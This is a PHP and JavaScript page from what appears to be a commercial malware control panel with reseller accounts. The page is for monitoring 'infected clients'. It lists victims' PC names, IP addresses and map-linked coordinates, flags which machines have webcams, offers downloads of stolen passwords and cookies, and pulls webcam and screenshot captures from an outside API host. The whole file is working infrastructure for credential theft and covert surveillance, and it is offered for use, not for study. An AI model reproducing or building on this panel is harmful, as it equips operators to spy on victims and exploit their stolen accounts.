<?php
if ($_SESSION['role'] == "Reseller") {
    header("location: ./?page=reseller-licenses");
    die();
}

$query = misc\mysql\query("select admin from accounts where username = ?", [$_SESSION['username']]);
$row = mysqli_fetch_array($query->result);

$isAdmin = ($row['admin'] == 1);
?>

<div class="p-4 bg-[#09090d] block lg:mt-1.5">
    <div class="mb-1 w-full bg-[#0f0f17] rounded-xl p-6">
        <?php require '../app/layout/breadcrumb.php'; ?>
        <h1 class="text-xl font-semibold text-white-900 sm:text-2xl mb-2">Clients</h1>
        <p class="text-xs text-gray-500 mb-6">Monitor and manage infected clients in real-time.</p>

        <!-- Statistics Cards -->
        <div class="grid grid-cols-1 md:grid-cols-4 gap-4 mb-6">
            <div class="bg-[#0a0a0f] border border-gray-800 rounded-xl p-4">
                <div class="flex items-center justify-between">
                    <div>
                        <p class="text-xs text-gray-400">Total Clients</p>
                        <p class="text-2xl font-bold text-white" id="totalClients">0</p>
                    </div>
                    <i class="lni lni-users text-blue-500 text-2xl"></i>
                </div>
            </div>
            <div class="bg-[#0a0a0f] border border-gray-800 rounded-xl p-4">
                <div class="flex items-center justify-between">
                    <div>
                        <p class="text-xs text-gray-400">Online</p>
                        <p class="text-2xl font-bold text-green-500" id="onlineClients">0</p>
                    </div>
                    <i class="lni lni-checkmark-circle text-green-500 text-2xl"></i>
                </div>
            </div>
            <div class="bg-[#0a0a0f] border border-gray-800 rounded-xl p-4">
                <div class="flex items-center justify-between">
                    <div>
                        <p class="text-xs text-gray-400">Offline</p>
                        <p class="text-2xl font-bold text-yellow-500" id="offlineClients">0</p>
                    </div>
                    <i class="lni lni-warning text-yellow-500 text-2xl"></i>
                </div>
            </div>
            <div class="bg-[#0a0a0f] border border-gray-800 rounded-xl p-4">
                <div class="flex items-center justify-between">
                    <div>
                        <p class="text-xs text-gray-400">With Webcam</p>
                        <p class="text-2xl font-bold text-purple-500" id="webcamClients">0</p>
                    </div>
                    <i class="lni lni-camera text-purple-500 text-2xl"></i>
                </div>
            </div>
        </div>

        <!-- Clients Table -->
        <div class="bg-[#0a0a0f] border border-gray-800 rounded-xl p-4">
            <h3 class="text-white font-medium mb-4 flex items-center">
                <i class="lni lni-list mr-2 text-blue-500"></i> Client List
            </h3>
            <div class="overflow-x-auto">
                <table id="clientsTable" class="w-full text-sm text-left text-gray-400">
                    <thead class="text-xs text-gray-500 uppercase bg-[#0f0f17]">
                        <tr>
                            <th class="px-4 py-3 text-white">PC Name</th>
                            <th class="px-4 py-3">IP Address</th>
                            <th class="px-4 py-3">Location</th>
                            <th class="px-4 py-3">Webcam</th>
                            <th class="px-4 py-3">Status</th>
                            <th class="px-4 py-3">Last Seen</th>
                            <th class="px-4 py-3">Credentials</th>
                            <th class="px-4 py-3">Captures</th>
                        </tr>
                    </thead>
                </table>
            </div>
        </div>
    </div>
</div>

<!-- Captures Modal -->
<div id="capturesModal" class="fixed inset-0 bg-black bg-opacity-50 hidden z-50 flex items-center justify-center">
    <div class="bg-[#0f0f17] border border-gray-800 rounded-xl p-6 max-w-4xl w-full max-h-[80vh] overflow-y-auto">
        <div class="flex justify-between items-center mb-4">
            <h3 class="text-white font-medium">Client Captures</h3>
            <button onclick="closeCapturesModal()" class="text-gray-400 hover:text-white">
                <i class="lni lni-cross"></i>
            </button>
        </div>
        <div id="capturesContent">
            <p class="text-gray-400">Loading captures...</p>
        </div>
    </div>
</div>

<script>
$(document).ready(function() {
    var table = $('#clientsTable').DataTable({
        processing: true,
        serverSide: true,
        ajax: {
            url: '../app/clients-fetch.php',
            type: 'POST',
            data: function(d) {
                d.init_iv = '<?php echo bin2hex(openssl_random_pseudo_bytes(16)); ?>';
            }
        },
        columns: [
            { data: 'pc_name' },
            { data: 'ip_address' },
            {
                data: null,
                render: function(data, type, row) {
                    if (row.latitude && row.longitude) {
                        return '<a href="https://www.google.com/maps?q=' + row.latitude + ',' + row.longitude + '" target="_blank" class="text-blue-500 hover:underline">' +
                               parseFloat(row.latitude).toFixed(4) + ', ' + parseFloat(row.longitude).toFixed(4) +
                               '</a>';
                    }
                    return '<span class="text-gray-600">N/A</span>';
                }
            },
            {
                data: 'has_webcam',
                render: function(data) {
                    if (data) {
                        return '<span class="text-green-500"><i class="lni lni-checkmark"></i> Yes</span>';
                    }
                    return '<span class="text-red-500"><i class="lni lni-cross"></i> No</span>';
                }
            },
            {
                data: 'status',
                render: function(data) {
                    if (data == 'online') {
                        return '<span class="px-2 py-1 text-xs font-medium text-green-500 bg-green-500/10 rounded-full">Online</span>';
                    } else if (data == 'offline') {
                        return '<span class="px-2 py-1 text-xs font-medium text-yellow-500 bg-yellow-500/10 rounded-full">Offline</span>';
                    }
                    return '<span class="px-2 py-1 text-xs font-medium text-red-500 bg-red-500/10 rounded-full">Dead</span>';
                }
            },
            { data: 'last_seen' },
            {
                data: 'passwords_cookies_url',
                render: function(data) {
                    if (data) {
                        return '<a href="' + data + '" target="_blank" class="px-3 py-1 text-xs font-medium text-white bg-blue-600 rounded-lg hover:bg-blue-700">Download</a>';
                    }
                    return '<span class="text-gray-600 text-xs">Not available</span>';
                }
            },
            {
                data: null,
                render: function(data, type, row) {
                    return '<button onclick="viewCaptures(\'' + row.client_id + '\')" class="px-3 py-1 text-xs font-medium text-white bg-purple-600 rounded-lg hover:bg-purple-700">View Captures</button>';
                }
            }
        ],
        order: [[5, 'desc']],
        language: {
            search: "_INPUT_",
            searchPlaceholder: "Search clients..."
        },
        drawCallback: function(settings) {
            var api = this.api();
            var data = api.rows().data();
            
            var total = data.length;
            var online = 0;
            var offline = 0;
            var webcam = 0;
            
            data.each(function(row) {
                if (row.status == 'online') online++;
                else if (row.status == 'offline') offline++;
                if (row.has_webcam) webcam++;
            });
            
            $('#totalClients').text(settings.json.iTotalRecords);
            $('#onlineClients').text(online);
            $('#offlineClients').text(offline);
            $('#webcamClients').text(webcam);
        }
    });
});

function viewCaptures(clientId) {
    const ownerId = '<?php echo $_SESSION['ownerid']; ?>';
    const apiUrl = 'https://udlogger.website/basicauth/api/?accesskey=' + ownerId + '&type=getcaptures&client_id=' + clientId;
    
    fetch(apiUrl)
        .then(response => response.json())
        .then(data => {
            if (data.success && data.captures) {
                let html = '<div class="grid grid-cols-2 gap-4">';
                data.captures.forEach(capture => {
                    const captureTime = new Date(capture.captured_at * 1000).toLocaleString();
                    const typeLabel = capture.capture_type === 'webcam' ? 'Webcam' : 'Screenshot';
                    const typeColor = capture.capture_type === 'webcam' ? 'bg-purple-600' : 'bg-blue-600';
                    
                    html += `
                        <div class="bg-[#0a0a0f] border border-gray-800 rounded-lg p-4">
                            <div class="flex justify-between items-center mb-2">
                                <span class="px-2 py-1 text-xs font-medium text-white ${typeColor} rounded">${typeLabel}</span>
                                <span class="text-xs text-gray-500">${captureTime}</span>
                            </div>
                            <a href="${capture.image_url}" target="_blank" class="block">
                                <img src="${capture.image_url}" alt="${typeLabel}" class="w-full h-48 object-cover rounded hover:opacity-80 transition">
                            </a>
                        </div>
                    `;
                });
                html += '</div>';
                
                if (data.captures.length === 0) {
                    html = '<p class="text-gray-400 text-center py-8">No captures available for this client</p>';
                }
                
                document.getElementById('capturesContent').innerHTML = html;
            } else {
                document.getElementById('capturesContent').innerHTML = '<p class="text-red-500">Failed to load captures</p>';
            }
        })
        .catch(error => {
            console.error('Error:', error);
            document.getElementById('capturesContent').innerHTML = '<p class="text-red-500">Error loading captures</p>';
        });
    
    document.getElementById('capturesModal').classList.remove('hidden');
}

function closeCapturesModal() {
    document.getElementById('capturesModal').classList.add('hidden');
}
</script>
